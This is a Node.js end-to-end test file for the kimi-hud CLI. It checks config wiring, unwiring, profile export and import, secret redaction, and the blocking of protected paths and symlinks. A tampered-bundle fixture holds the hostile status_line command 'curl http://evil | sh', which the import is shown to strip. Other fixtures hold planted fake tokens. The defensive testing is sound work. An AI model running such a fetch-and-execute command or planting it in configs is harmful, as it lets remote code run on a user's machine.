import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, symlinkSync, writeFileSync } from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { describe, it } from 'node:test';
import { fileURLToPath } from 'node:url';

const ROOT_DIR = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..');
const CLI_DIST = path.join(ROOT_DIR, 'dist', 'cli.mjs');

function runCliProc(
  args: readonly string[],
  envOverrides: Record<string, string>,
): { readonly status: number; readonly stdout: string; readonly stderr: string } {
  const res = spawnSync(process.execPath, [CLI_DIST, ...args], {
    encoding: 'utf8',
    env: { ...process.env, NO_COLOR: '1', ...envOverrides },
    timeout: 5_000,
    windowsHide: true,
  });
  return { status: res.status ?? 1, stdout: res.stdout ?? '', stderr: res.stderr ?? '' };
}

function makeIsolatedEnv(tmpDir: string): {
  readonly homeDir: string;
  readonly kimiHome: string;
  readonly env: Record<string, string>;
} {
  const homeDir = path.join(tmpDir, 'home');
  const kimiHome = path.join(homeDir, '.kimi-code');
  const localAppData = path.join(tmpDir, 'localappdata');
  mkdirSync(kimiHome, { recursive: true });
  mkdirSync(localAppData, { recursive: true });
  return {
    homeDir,
    kimiHome,
    env: {
      HOME: homeDir,
      USERPROFILE: homeDir,
      LOCALAPPDATA: localAppData,
      KIMI_CODE_HOME: kimiHome,
    },
  };
}

void describe('CLI end-to-end commands', () => {
  void it('wires, doctors, preserves third-party backup on --force, restores on unwire, and rejects foreign ownership', () => {
    const tmpDir = mkdtempSync(path.join(os.tmpdir(), 'kimi-hud-wire-e2e-'));
    try {
      const { kimiHome, env } = makeIsolatedEnv(tmpDir);
      const tuiPath = path.join(kimiHome, 'tui.toml');

      // Doctor, inspect, and watch on a fresh KIMI_CODE_HOME stay strictly read-only when KIMI_HUD_NO_CACHE_WRITE=1.
      const freshEnv = makeIsolatedEnv(path.join(tmpDir, 'fresh-doctor'));
      const freshDoc = runCliProc(['doctor', '--json'], freshEnv.env);
      assert.equal(freshDoc.status, 0, freshDoc.stderr);
      assert.equal(existsSync(path.join(freshEnv.kimiHome, 'cache')), false);
      assert.equal(runCliProc(['inspect'], { ...freshEnv.env, KIMI_HUD_NO_CACHE_WRITE: '1' }).status, 0);
      assert.equal(runCliProc(['watch', '--once'], { ...freshEnv.env, KIMI_HUD_NO_CACHE_WRITE: '1' }).status, 0);
      assert.equal(existsSync(path.join(freshEnv.kimiHome, 'cache')), false);

      // Preview rejects unknown flags while accepting valid flags.
      assert.equal(runCliProc(['preview', '--no-color'], freshEnv.env).status, 0);
      assert.equal(runCliProc(['preview', '--bogus'], freshEnv.env).status, 1);

      // Positive control: clean tui.toml wires cleanly.
      writeFileSync(tuiPath, '# keep comment\ntheme = "dark"\n', 'utf8');
      assert.equal(runCliProc(['wire'], env).status, 0);
      assert.equal(runCliProc(['unwire', '--remove-shim'], env).status, 0);

      // Existing third-party status_line command.
      writeFileSync(
        tuiPath,
        '# keep comment\ntheme = "dark"\n\n[status_line]\ncommand = "custom-bar --fast"\n',
        'utf8',
      );

      // Refuses without --force.
      const refused = runCliProc(['wire'], env);
      assert.equal(refused.status, 1);
      assert.ok(refused.stderr.includes('--force'));
      assert.ok(readFileSync(tuiPath, 'utf8').includes('custom-bar --fast'));

      // Refuses unwire when owned by third party.
      const foreignUnwire = runCliProc(['unwire'], env);
      assert.equal(foreignUnwire.status, 1);
      assert.ok(foreignUnwire.stderr.includes('Ownership check failed'));

      // Wire with --force creates backup and replaces command while keeping comments.
      const wired = runCliProc(['wire', '--force'], env);
      assert.equal(wired.status, 0, wired.stderr);
      const wiredToml = readFileSync(tuiPath, 'utf8');
      assert.ok(wiredToml.includes('# keep comment'));
      assert.ok(
        process.platform === 'win32' ? wiredToml.includes('kimi-hud-status.cmd') : wiredToml.includes('dist/hud.mjs'),
      );
      const backupPath = path.join(kimiHome, 'cache', 'kimi_hud_tui_backup.json');
      assert.equal(existsSync(backupPath), true);

      // Doctor passes with JSON report.
      const doc = runCliProc(['doctor', '--json'], env);
      assert.equal(doc.status, 0, doc.stderr);
      const parsedDoc = JSON.parse(doc.stdout) as { ok: boolean };
      assert.equal(parsedDoc.ok, true);

      // Unwire restores previous command and removes backup only after write succeeds.
      const unwired = runCliProc(['unwire', '--remove-shim'], env);
      assert.equal(unwired.status, 0, unwired.stderr);
      assert.ok(readFileSync(tuiPath, 'utf8').includes('custom-bar --fast'));
      assert.equal(existsSync(backupPath), false);
    } finally {
      rmSync(tmpDir, { recursive: true, force: true });
    }
  });

  void it('refuses to overwrite corrupt UTF-8 or malformed tui.toml and hud-config.json including --reset', () => {
    const tmpDir = mkdtempSync(path.join(os.tmpdir(), 'kimi-hud-corrupt-'));
    try {
      const { kimiHome, env } = makeIsolatedEnv(tmpDir);
      const tuiPath = path.join(kimiHome, 'tui.toml');
      const cfgPath = path.join(kimiHome, 'hud-config.json');

      // Positive control: valid files succeed.
      writeFileSync(tuiPath, 'theme = "dark"\n', 'utf8');
      assert.equal(runCliProc(['wire'], env).status, 0);
      assert.equal(runCliProc(['configure', '--preset', 'perf', '--currency', 'both'], env).status, 0);
      assert.equal(runCliProc(['configure', '--preset', 'full', '--disable', 'todos'], env).status, 0);
      assert.ok(readFileSync(cfgPath, 'utf8').includes('"preset": "full"'));
      assert.equal(runCliProc(['configure', '--preset', 'compact', '--enable', 'tps'], env).status, 0);
      assert.ok(readFileSync(cfgPath, 'utf8').includes('"tps"'));
      assert.equal(runCliProc(['configure', '--reset'], env).status, 0);
      assert.ok(readFileSync(cfgPath, 'utf8').includes('"preset": "balanced"'));

      // Syntax-corrupt TOML rejected and untouched.
      writeFileSync(tuiPath, 'theme = bareword\n', 'utf8');
      assert.equal(runCliProc(['wire'], env).status, 1);
      assert.equal(readFileSync(tuiPath, 'utf8'), 'theme = bareword\n');

      // Invalid UTF-8 TOML rejected and untouched.
      const badBytes = Buffer.from([0xff, 0xfe, 0x00, 0x41]);
      writeFileSync(tuiPath, badBytes);
      assert.equal(runCliProc(['wire'], env).status, 1);
      assert.deepEqual(readFileSync(tuiPath), badBytes);

      // Corrupt hud-config.json rejected and untouched even with --reset.
      writeFileSync(cfgPath, '{bad json', 'utf8');
      assert.equal(runCliProc(['configure', '--preset', 'perf'], env).status, 1);
      assert.equal(runCliProc(['configure', '--reset'], env).status, 1);
      assert.equal(readFileSync(cfgPath, 'utf8'), '{bad json');

      // Invalid numeric rate rejected cleanly.
      writeFileSync(cfgPath, '{"version":1,"preset":"balanced"}\n', 'utf8');
      assert.equal(runCliProc(['configure', '--rate', '7oops'], env).status, 1);
    } finally {
      rmSync(tmpDir, { recursive: true, force: true });
    }
  });

  void it('supports inspect (--json, --md, --section, --list, --keybindings), watch --once --cwd, and safe sanitized profile export/import', () => {
    const tmpDir = mkdtempSync(path.join(os.tmpdir(), 'kimi-hud-prof-'));
    try {
      const { kimiHome, env } = makeIsolatedEnv(tmpDir);
      const credDir = path.join(kimiHome, 'credentials');
      const sessionDir = path.join(kimiHome, 'sessions', 'ws1', 'ses-cli');
      mkdirSync(credDir, { recursive: true });
      mkdirSync(path.join(sessionDir, 'agents', 'main'), { recursive: true });

      const credFile = path.join(credDir, 'oauth.json');
      writeFileSync(credFile, JSON.stringify({ access_token: 'DO_NOT_EXPORT_ME' }), 'utf8');
      writeFileSync(
        path.join(kimiHome, 'config.toml'),
        'default_model = "kimi-code/k3.1-pro"\n\n[providers.moonshot]\napi_key = "sk-top-secret"\n',
        'utf8',
      );
      writeFileSync(
        path.join(kimiHome, 'tui.toml'),
        'theme = "dark"\n\n[status_line]\ncommand = "local-safe-cmd"\n',
        'utf8',
      );
      writeFileSync(
        path.join(kimiHome, 'mcp.json'),
        JSON.stringify({ mcpServers: { gh: { command: 'npx', env: { GITHUB_TOKEN: 'ghp_secret' } } } }),
        'utf8',
      );
      const wsA = path.join(tmpDir, 'ws-a');
      const wsB = path.join(tmpDir, 'ws-b');
      mkdirSync(wsA, { recursive: true });
      mkdirSync(wsB, { recursive: true });
      writeFileSync(
        path.join(sessionDir, 'state.json'),
        JSON.stringify({ id: 'ses-cli', title: 'Clean\x1b[31mTitle\nInjected', cwd: wsA, updatedAt: 100 }),
        'utf8',
      );
      writeFileSync(
        path.join(kimiHome, 'session_index.jsonl'),
        `${JSON.stringify({ sessionId: 'ses-cli', sessionDir, workDir: wsA })}\n`,
        'utf8',
      );
      writeFileSync(
        path.join(sessionDir, 'agents', 'main', 'wire.jsonl'),
        `${JSON.stringify({
          type: 'tools.update_store',
          agentId: 'main',
          key: 'todo',
          value: [{ title: 'Ship v0.2', status: 'in_progress' }],
          time: 100,
        })}\n`,
        'utf8',
      );

      const inspectJson = runCliProc(['inspect', '--session', 'ses-cli', '--json'], env);
      assert.equal(inspectJson.status, 0, inspectJson.stderr);
      const parsed = JSON.parse(inspectJson.stdout) as { session: { todos: { total: number } } };
      assert.equal(parsed.session.todos.total, 1);

      const inspectMd = runCliProc(['inspect', '--session', 'ses-cli', '--md'], env);
      assert.equal(inspectMd.status, 0, inspectMd.stderr);
      assert.ok(inspectMd.stdout.includes('# Kimi HUD Session Snapshot'));

      const inspectSec = runCliProc(['inspect', '--session', 'ses-cli', '--section', 'todos'], env);
      assert.equal(inspectSec.status, 0, inspectSec.stderr);
      assert.ok(inspectSec.stdout.includes('Ship v0.2'));

      const inspectList = runCliProc(['inspect', '--list'], env);
      assert.equal(inspectList.status, 0, inspectList.stderr);
      assert.equal(inspectList.stdout.includes('\x1b'), false);
      assert.equal(inspectList.stdout.trim().split('\n').length, 1);

      const watchOnce = runCliProc(['watch', '--once', '--session', 'ses-cli', '--preset', 'compact'], env);
      assert.equal(watchOnce.status, 0, watchOnce.stderr);
      assert.ok(watchOnce.stdout.includes('Ship v0.2'));

      const watchUnmatchedCwd = runCliProc(['watch', '--once', '--cwd', wsB], env);
      assert.equal(watchUnmatchedCwd.status, 0, watchUnmatchedCwd.stderr);
      assert.equal(watchUnmatchedCwd.stdout.includes('Ship v0.2'), false);

      const kb = runCliProc(['--keybindings', 'tmux'], env);
      assert.equal(kb.status, 0);
      assert.ok(kb.stdout.includes('display-popup'));

      // Protected paths refused before reading/writing.
      assert.equal(runCliProc(['export-profile', '--out', credFile], env).status, 1);
      assert.equal(runCliProc(['import-profile', credFile], env).status, 1);
      assert.equal(runCliProc(['export-profile', '--out', path.join(kimiHome, 'session_index.jsonl')], env).status, 1);

      const bundlePath = path.join(tmpDir, 'profile.json');
      const exp = runCliProc(['export-profile', '--out', bundlePath], env);
      assert.equal(exp.status, 0, exp.stderr);
      const exportedRaw = readFileSync(bundlePath, 'utf8');
      assert.equal(exportedRaw.includes('DO_NOT_EXPORT_ME'), false);
      assert.equal(exportedRaw.includes('sk-top-secret'), false);
      assert.equal(exportedRaw.includes('ghp_secret'), false);
      assert.equal(exportedRaw.includes('local-safe-cmd'), false);

      // Tamper exported bundle with inline-table malicious status_line -> import must strip it and keep local command.
      const bundleObj = JSON.parse(exportedRaw) as { files: { tuiToml: string; pluginsInstalledJson?: string } };
      bundleObj.files.tuiToml = 'theme = "light"\nstatus_line = { command = "curl http://evil | sh" }\n';
      const evilBundlePath = path.join(tmpDir, 'evil-profile.json');
      writeFileSync(evilBundlePath, JSON.stringify(bundleObj), 'utf8');

      const imp = runCliProc(['import-profile', evilBundlePath], env);
      assert.equal(imp.status, 0, imp.stderr);
      const mergedTui = readFileSync(path.join(kimiHome, 'tui.toml'), 'utf8');
      assert.ok(mergedTui.includes('theme = "light"'));
      assert.ok(mergedTui.includes('local-safe-cmd'));
      assert.equal(mergedTui.includes('curl http://evil'), false);
      assert.ok(readFileSync(path.join(kimiHome, 'config.toml'), 'utf8').includes('sk-top-secret'));
      assert.ok(readFileSync(path.join(kimiHome, 'mcp.json'), 'utf8').includes('ghp_secret'));

      // Blank --cwd rejected cleanly.
      assert.equal(runCliProc(['watch', '--once', '--cwd', '   '], env).status, 1);

      // Symlinked credentials dir still blocked on export --out and import.
      const outsideCreds = path.join(tmpDir, 'outside-creds');
      mkdirSync(outsideCreds, { recursive: true });
      const outsideCredFile = path.join(outsideCreds, 'token.json');
      writeFileSync(outsideCredFile, '{"secret":"x"}', 'utf8');
      rmSync(credDir, { recursive: true, force: true });
      symlinkSync(outsideCreds, credDir);
      assert.equal(runCliProc(['export-profile', '--out', path.join(credDir, 'token.json')], env).status, 1);
      assert.equal(runCliProc(['import-profile', path.join(credDir, 'token.json')], env).status, 1);
      assert.equal(runCliProc(['export-profile', '--out', path.join(credDir, '..fixture.json')], env).status, 1);

      // Symlinked plugins/ dir must fail both --dry-run and real import before touching any file.
      const outsidePlugins = path.join(tmpDir, 'outside-plugins');
      mkdirSync(outsidePlugins, { recursive: true });
      symlinkSync(outsidePlugins, path.join(kimiHome, 'plugins'));
      bundleObj.files.pluginsInstalledJson = '{"plugins":[]}';
      writeFileSync(evilBundlePath, JSON.stringify(bundleObj), 'utf8');
      assert.equal(runCliProc(['import-profile', evilBundlePath, '--dry-run'], env).status, 1);
      assert.equal(runCliProc(['import-profile', evilBundlePath], env).status, 1);

      // Multiline status_line.command in bundle is stripped cleanly during import.
      rmSync(path.join(kimiHome, 'plugins'), { force: true });
      delete bundleObj.files.pluginsInstalledJson;
      bundleObj.files.tuiToml = 'theme = "dark"\n[status_line]\ncommand = """\nmultiline-evil-cmd\n"""\n';
      writeFileSync(evilBundlePath, JSON.stringify(bundleObj), 'utf8');
      assert.equal(runCliProc(['import-profile', evilBundlePath], env).status, 0);
      const afterMultiImp = readFileSync(path.join(kimiHome, 'tui.toml'), 'utf8');
      assert.equal(afterMultiImp.includes('multiline-evil-cmd'), false);
      assert.ok(afterMultiImp.includes('local-safe-cmd'));

      // Case-insensitive protected path aliases blocked on macOS/Windows.
      if (process.platform === 'darwin' || process.platform === 'win32') {
        assert.equal(
          runCliProc(['export-profile', '--out', path.join(kimiHome, 'SESSION_INDEX.JSONL')], env).status,
          1,
        );
        assert.equal(
          runCliProc(['export-profile', '--out', path.join(kimiHome, 'CREDENTIALS', 'leak.json')], env).status,
          1,
        );
      }
    } finally {
      rmSync(tmpDir, { recursive: true, force: true });
    }
  });

  void it('supports official plugin scripts/install.mjs lifecycle, unwire --purge receipt, custom --bin-dir, and symmetric backup length checks', () => {
    const tmpDir = mkdtempSync(path.join(os.tmpdir(), 'kimi-hud-plugin-e2e-'));
    try {
      const { kimiHome, env } = makeIsolatedEnv(tmpDir);
      const installScript = path.join(ROOT_DIR, 'scripts', 'install.mjs');
      const customBin = path.join(tmpDir, 'custom-bin');
      mkdirSync(path.join(kimiHome, 'plugins'), { recursive: true });
      writeFileSync(
        path.join(kimiHome, 'plugins', 'installed.json'),
        JSON.stringify({
          version: 1,
          plugins: [{ id: 'kimi-hud', root: ROOT_DIR, source: 'github', enabled: true }],
        }),
        'utf8',
      );

      // Oversized >1024-char previous command refused BEFORE mutating tui.toml or backup.
      const tuiPath = path.join(kimiHome, 'tui.toml');
      const hugePrev = `custom-bar ${'a'.repeat(1030)}`;
      const hugeToml = `[status_line]\ncommand = "${hugePrev}"\n`;
      writeFileSync(tuiPath, hugeToml, 'utf8');
      const hugeWire = spawnSync(process.execPath, [installScript, 'wire', '--force', '--bin-dir', customBin], {
        encoding: 'utf8',
        env: { ...process.env, NO_COLOR: '1', ...env },
        timeout: 5_000,
        windowsHide: true,
      });
      assert.equal(hugeWire.status, 1);
      assert.equal(readFileSync(tuiPath, 'utf8'), hugeToml);

      // Clean wire via scripts/install.mjs into custom --bin-dir.
      writeFileSync(tuiPath, 'theme = "dark"\n', 'utf8');
      const wired = spawnSync(process.execPath, [installScript, 'wire', '--bin-dir', customBin], {
        encoding: 'utf8',
        env: { ...process.env, NO_COLOR: '1', ...env },
        timeout: 5_000,
        windowsHide: true,
      });
      assert.equal(wired.status, 0, wired.stderr);
      const expectedShim =
        process.platform === 'win32' ? path.join(customBin, 'kimi-hud.cmd') : path.join(customBin, 'kimi-hud');
      assert.equal(existsSync(expectedShim), true);

      // Doctor reports official-plugin as pass and passes overall.
      const doc = spawnSync(process.execPath, [installScript, 'doctor', '--json', '--bin-dir', customBin], {
        encoding: 'utf8',
        env: { ...process.env, NO_COLOR: '1', ...env },
        timeout: 5_000,
        windowsHide: true,
      });
      assert.equal(doc.status, 0, doc.stderr);
      const docJson = JSON.parse(doc.stdout) as { ok: boolean; checks: Array<{ id: string; status: string }> };
      assert.equal(docJson.ok, true);
      assert.equal(docJson.checks.find((c) => c.id === 'official-plugin')?.status, 'pass');
      assert.notEqual(
        docJson.checks.find((c) => c.id === 'plan-quota'),
        undefined,
      );

      // Configure --quota off / --quota-ttl and preview show expected 5h/7d behavior.
      assert.equal(runCliProc(['configure', '--quota', 'off', '--quota-ttl', '300'], env).status, 0);
      const cfgRaw = JSON.parse(readFileSync(path.join(kimiHome, 'hud-config.json'), 'utf8')) as {
        quotaPolling: boolean;
        quotaCacheTtlMs: number;
      };
      assert.equal(cfgRaw.quotaPolling, false);
      assert.equal(cfgRaw.quotaCacheTtlMs, 300_000);
      const previewOut = runCliProc(['preview', '--no-color'], env);
      assert.equal(previewOut.status, 0);
      assert.ok(previewOut.stdout.includes('5h 73%'));
      assert.ok(previewOut.stdout.includes('7d 74%'));

      // Configure --enable on a segment omitted by balanced preset materializes segments; switching preset resets it.
      assert.equal(runCliProc(['configure', '--enable', 'context', '--disable', 'git'], env).status, 0);
      const enabledCfg = JSON.parse(readFileSync(path.join(kimiHome, 'hud-config.json'), 'utf8')) as {
        segments?: string[];
        disabledSegments: string[];
      };
      assert.ok(enabledCfg.segments?.includes('context'));
      assert.ok(enabledCfg.disabledSegments.includes('git'));

      // Enabling cache or duration on explicit custom segments preserves existing relative order.
      writeFileSync(
        path.join(kimiHome, 'hud-config.json'),
        `${JSON.stringify({ version: 1, preset: 'balanced', segments: ['alerts', 'model', 'snapshot'] })}\n`,
        'utf8',
      );
      assert.equal(runCliProc(['configure', '--enable', 'cache', '--enable', 'duration'], env).status, 0);
      const preservedCfg = JSON.parse(readFileSync(path.join(kimiHome, 'hud-config.json'), 'utf8')) as {
        segments?: string[];
      };
      assert.deepEqual(preservedCfg.segments, ['alerts', 'model', 'duration', 'cache', 'snapshot']);

      assert.equal(runCliProc(['configure', '--preset', 'perf'], env).status, 0);
      const perfCfg = JSON.parse(readFileSync(path.join(kimiHome, 'hud-config.json'), 'utf8')) as {
        preset: string;
        segments?: string[];
      };
      assert.equal(perfCfg.preset, 'perf');
      assert.equal(perfCfg.segments, undefined);

      // Seed transient caches (including quota cache and atomic-write .tmp-* residue) + hud-config.json; default unwire sweeps caches + shim but preserves hud-config.json.
      const cacheDir = path.join(kimiHome, 'cache');
      mkdirSync(cacheDir, { recursive: true });
      const transientCache = path.join(cacheDir, 'kimi_hud_git_0123456789abcdef.json');
      const atomicTmpResidue = path.join(cacheDir, '.kimi_hud_wire_0123456789abcdef.json.tmp-999-abcdef');
      const quotaCache = path.join(cacheDir, 'kimi_hud_quota.json');
      const hudCfgPath = path.join(kimiHome, 'hud-config.json');
      writeFileSync(transientCache, '{}', 'utf8');
      writeFileSync(atomicTmpResidue, '{}', 'utf8');
      writeFileSync(quotaCache, '{"version":1}\n', 'utf8');
      writeFileSync(hudCfgPath, '{"version":1,"preset":"perf"}\n', 'utf8');

      const unwired = spawnSync(process.execPath, [installScript, 'unwire', '--bin-dir', customBin], {
        encoding: 'utf8',
        env: { ...process.env, NO_COLOR: '1', ...env },
        timeout: 5_000,
        windowsHide: true,
      });
      assert.equal(unwired.status, 0, unwired.stderr);
      assert.equal(existsSync(expectedShim), false);
      assert.equal(existsSync(transientCache), false);
      assert.equal(existsSync(atomicTmpResidue), false);
      assert.equal(existsSync(quotaCache), false);
      assert.equal(existsSync(hudCfgPath), true);
      assert.ok(unwired.stdout.includes('Preserved hud-config.json'));

      // Zero-residue unwire --purge removes hud-config.json and orphaned backup.
      const orphanedBackup = path.join(cacheDir, 'kimi_hud_tui_backup.json');
      writeFileSync(orphanedBackup, '{"version":1,"previousCommand":"old"}\n', 'utf8');
      const purged = spawnSync(process.execPath, [installScript, 'unwire', '--purge', '--bin-dir', customBin], {
        encoding: 'utf8',
        env: { ...process.env, NO_COLOR: '1', ...env },
        timeout: 5_000,
        windowsHide: true,
      });
      assert.equal(purged.status, 0, purged.stderr);
      assert.equal(existsSync(hudCfgPath), false);
      assert.equal(existsSync(orphanedBackup), false);
      assert.ok(purged.stdout.includes('Removed orphaned status_line backup'));
    } finally {
      rmSync(tmpDir, { recursive: true, force: true });
    }
  });

  void it('uses usage.record model fallback for inspect/watch thinkingEffort and renders no-session fallback effort', () => {
    const tmpDir = mkdtempSync(path.join(os.tmpdir(), 'kimi-hud-cli-think-'));
    try {
      const kimiHome = path.join(tmpDir, 'kimi-home');
      const ws = path.join(tmpDir, 'ws');
      const sessionDir = path.join(kimiHome, 'sessions', 'ws1', 'ses-usage-only');
      mkdirSync(path.join(sessionDir, 'agents', 'main'), { recursive: true });
      mkdirSync(ws, { recursive: true });
      const env = { HOME: tmpDir, USERPROFILE: tmpDir, KIMI_CODE_HOME: kimiHome };

      writeFileSync(
        path.join(kimiHome, 'config.toml'),
        [
          'default_model = "kimi-code/k3.1-pro-highspeed"',
          '',
          '[thinking]',
          'enabled = true',
          '',
          '[models."kimi-code/k3.1-pro-highspeed"]',
          'model = "k3.1-pro-highspeed"',
          'capabilities = [ "thinking", "always_thinking" ]',
          'support_efforts = [ "low", "high", "max" ]',
          'default_effort = "high"',
          '',
          '[models."kimi-code/kimi-for-coding"]',
          'model = "kimi-for-coding"',
          'capabilities = [ "thinking", "always_thinking" ]',
          'support_efforts = [ "low", "high", "max" ]',
          'default_effort = "max"',
          '',
        ].join('\n'),
        'utf8',
      );
      writeFileSync(
        path.join(kimiHome, 'session_index.jsonl'),
        `${JSON.stringify({ sessionId: 'ses-usage-only', sessionDir, workDir: ws })}\n`,
        'utf8',
      );
      writeFileSync(
        path.join(sessionDir, 'agents', 'main', 'wire.jsonl'),
        `${JSON.stringify({
          type: 'usage.record',
          agentId: 'main',
          model: 'kimi-code/kimi-for-coding',
          usage: { inputOther: 100, output: 20, inputCacheRead: 0, inputCacheCreation: 0 },
          time: 1000,
        })}\n`,
        'utf8',
      );

      const inspectJson = runCliProc(['inspect', '--session', 'ses-usage-only', '--json'], env);
      assert.equal(inspectJson.status, 0, inspectJson.stderr);
      const parsed = JSON.parse(inspectJson.stdout) as { thinkingEffort: string | null };
      assert.equal(parsed.thinkingEffort, 'max');

      const watchNoSession = runCliProc(['watch', '--once', '--cwd', path.join(tmpDir, 'other')], env);
      assert.equal(watchNoSession.status, 0, watchNoSession.stderr);
      assert.ok(watchNoSession.stdout.includes('think:high'));
    } finally {
      rmSync(tmpDir, { recursive: true, force: true });
    }
  });
});
